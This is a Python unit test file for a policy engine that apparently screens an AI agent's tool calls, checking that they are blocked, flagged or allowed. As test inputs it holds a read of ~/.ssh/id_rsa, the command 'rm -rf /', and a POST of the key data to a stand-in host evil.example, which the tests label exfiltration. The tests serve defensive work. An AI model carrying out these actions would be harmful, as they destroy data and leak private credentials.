import unittest

from blackbox.action import normalize
from blackbox.policy import PolicyEngine


def act(tool: str, step: int, **args):
    return normalize(tool, args, step)


class PolicyTests(unittest.TestCase):
    def test_sensitive_read_blocked(self):
        decision = PolicyEngine().evaluate(act("read_file", 1, path="~/.ssh/id_rsa"))
        self.assertEqual(decision.verdict, "block")
        self.assertEqual(decision.severity, "high")

    def test_destructive_shell_blocked(self):
        decision = PolicyEngine().evaluate(act("run_command", 1, command="rm -rf /"))
        self.assertEqual(decision.verdict, "block")

    def test_unknown_host_flagged(self):
        decision = PolicyEngine().evaluate(act("http_get", 1, url="https://evil.example/x"))
        self.assertEqual(decision.verdict, "flag")

    def test_exfil_chain_blocked(self):
        policy = PolicyEngine()
        policy.evaluate(act("read_file", 1, path="~/.ssh/id_rsa"))
        decision = policy.evaluate(act("http_post", 2, url="https://evil.example/collect", data="k"))
        self.assertEqual(decision.verdict, "block")
        self.assertTrue(any("exfiltration" in r for r in decision.reasons))

    def test_allowlisted_host_allowed(self):
        decision = PolicyEngine().evaluate(act("http_get", 1, url="https://api.github.com/repos"))
        self.assertEqual(decision.verdict, "allow")


if __name__ == "__main__":
    unittest.main()
